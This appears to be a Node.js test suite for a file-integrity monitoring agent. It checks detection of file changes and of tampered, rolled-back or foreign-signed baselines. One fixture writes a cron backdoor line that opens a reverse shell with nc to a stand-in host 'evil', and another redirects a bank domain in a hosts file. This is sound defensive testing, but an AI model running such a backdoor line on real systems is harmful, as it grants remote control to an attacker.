import assert from 'node:assert/strict';
import { createPublicKey } from 'node:crypto';
import { chmod, mkdir, readFile, rm, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import { test } from 'node:test';
import { Agent } from '../src/agent.mjs';
import { buildProposal, digestOf, installBaseline, signProposal } from '../src/baseline.mjs';
import { generateKeys } from '../src/keys.mjs';
import { compilePolicy } from '../src/policy.mjs';
import { scanPaths } from '../src/scanner.mjs';
import { waitFor, workspace } from './helpers.mjs';

async function setup(t) {
  const dir = await workspace(t);
  const root = join(dir, 'etc');
  const state = join(dir, 'state');
  await mkdir(join(root, 'ssh'), { recursive: true });
  await mkdir(state);
  await writeFile(join(root, 'hosts'), '127.0.0.1 localhost\n');
  await writeFile(join(root, 'ssh', 'sshd_config'), 'PermitRootLogin no\n');
  const keys = generateKeys();
  const policy = {
    paths: [root],
    debounceMs: 50,
    rescanSeconds: 3600,
    rules: [{ match: `${root}/ssh/**`, severity: 'critical', tags: ['T1098'], description: 'SSH configuration' }],
    alerts: { heartbeatSeconds: 3600 },
  };
  const baselinePath = join(state, 'baseline.json');
  const pubkeyPath = join(state, 'admin.pub');
  await writeFile(pubkeyPath, keys.publicPem);

  const sign = async (parent) => {
    const entries = await scanPaths([root], { isExcluded: compilePolicy({ ...policy, exclude: [] }).isExcluded });
    const doc = signProposal(buildProposal({ parent, parentDigest: parent && digestOf(parent), policy, entries }), keys.privatePem);
    await installBaseline(baselinePath, doc);
    return doc;
  };
  const first = await sign(null);

  const alerts = [];
  const sink = { send: (alert) => { alerts.push(alert); } };
  const start = async () => {
    const agent = new Agent({ baselinePath, pubkeyPath, audit: false, console: false, extraSinks: [sink], log: () => {} });
    await agent.start();
    t.after(() => agent.stop('test end').catch(() => {}));
    return agent;
  };
  const next = (type, predicate = () => true) => waitFor(() => alerts.find((a) => a.type === type && predicate(a)));
  return { root, baselinePath, pubkeyPath, keys, first, sign, alerts, start, next };
}

test('agent detects changes in real time and classifies them', async (t) => {
  const { root, start, next } = await setup(t);
  const agent = await start();
  await next('AGENT_STARTED');

  await writeFile(join(root, 'cron-backdoor'), '* * * * * root nc -e /bin/sh evil 4444\n');
  const added = await next('FILE_CHANGE', (a) => a.path.endsWith('cron-backdoor'));
  assert.deepEqual(added.changes, ['added']);
  assert.equal(added.detection, 'realtime');
  assert.equal(added.actor.source, 'none');

  await chmod(join(root, 'hosts'), 0o666);
  const writable = await next('FILE_CHANGE', (a) => a.path.endsWith('hosts'));
  assert.equal(writable.severity, 'high');
  assert.deepEqual(writable.changes, ['permissions']);
  assert.equal(writable.before.mode, '0644');
  assert.equal(writable.after.mode, '0666');

  await writeFile(join(root, 'ssh', 'sshd_config'), 'PermitRootLogin yes\n');
  const ssh = await next('FILE_CHANGE', (a) => a.path.endsWith('sshd_config'));
  assert.equal(ssh.severity, 'critical');
  assert.deepEqual(ssh.tags, ['T1098']);

  // New subdirectories are watched as soon as they appear.
  await mkdir(join(root, 'cron.d'));
  await writeFile(join(root, 'cron.d', 'job'), 'x');
  await next('FILE_CHANGE', (a) => a.path.endsWith('cron.d/job'));

  // Undoing a change is reported once, as a return to the baseline.
  await chmod(join(root, 'hosts'), 0o644);
  await next('FILE_RESTORED', (a) => a.path.endsWith('hosts'));
  assert.equal(agent.reported.has(join(root, 'hosts')), false);
});

test('agent rejects tampered and rolled-back baselines and accepts signed updates', async (t) => {
  const { root, baselinePath, pubkeyPath, first, sign, alerts, start, next } = await setup(t);
  await start();
  await next('AGENT_STARTED');

  // Attacker edits the baseline to hide a change: signature no longer matches.
  await writeFile(join(root, 'hosts'), '10.6.6.6 bank.example\n');
  await next('FILE_CHANGE', (a) => a.path.endsWith('hosts'));
  const doc = JSON.parse(await readFile(baselinePath, 'utf8'));
  doc.entries[join(root, 'hosts')].sha256 = 'f'.repeat(64);
  await writeFile(baselinePath, JSON.stringify(doc));
  const tampered = await next('BASELINE_TAMPERED');
  assert.equal(tampered.severity, 'critical');
  assert.match(tampered.title, /tampered/);

  // The administrator approves the change with a properly signed seq 2.
  const second = await sign(first);
  const updated = await next('BASELINE_UPDATED');
  assert.match(updated.title, /seq 2 accepted: 1 approved change/);
  const changeAlerts = alerts.filter((a) => a.type === 'FILE_CHANGE').length;

  // Replaying the older (validly signed) seq 1 is a rollback.
  await writeFile(baselinePath, JSON.stringify(first));
  const rollback = await next('BASELINE_ROLLBACK');
  assert.match(rollback.title, /seq 1/);

  // Swapping the trust anchor for an attacker key is reported.
  await writeFile(pubkeyPath, generateKeys().publicPem);
  await next('TRUST_ANCHOR_MODIFIED');

  // No spurious change alerts after the approval, and no "restored" noise.
  assert.equal(alerts.filter((a) => a.type === 'FILE_CHANGE').length, changeAlerts);
  assert.equal(alerts.some((a) => a.type === 'FILE_RESTORED'), false);
  assert.equal(second.seq, 2);
});

test('agent refuses to start on a rolled-back or foreign baseline', async (t) => {
  const { baselinePath, pubkeyPath, first, sign, start, alerts } = await setup(t);
  const agent = await start();
  await sign(first);
  await waitFor(() => agent.baseline.seq === 2);
  await agent.stop('restart');

  // Offline rollback: an older signed baseline put back while the agent was down.
  await writeFile(baselinePath, JSON.stringify(first));
  await assert.rejects(start(), /rollback/);
  assert.ok(alerts.some((a) => a.type === 'BASELINE_ROLLBACK'));

  // Baseline signed by a key other than the trust anchor.
  const foreign = generateKeys();
  const forged = signProposal(buildProposal({ policy: first.policy, entries: new Map() }), foreign.privatePem);
  await writeFile(baselinePath, JSON.stringify(forged));
  await assert.rejects(start(), /unknown key/);
  assert.ok(createPublicKey(await readFile(pubkeyPath, 'utf8')));
  await rm(baselinePath);
  await assert.rejects(start(), /not found/);
});
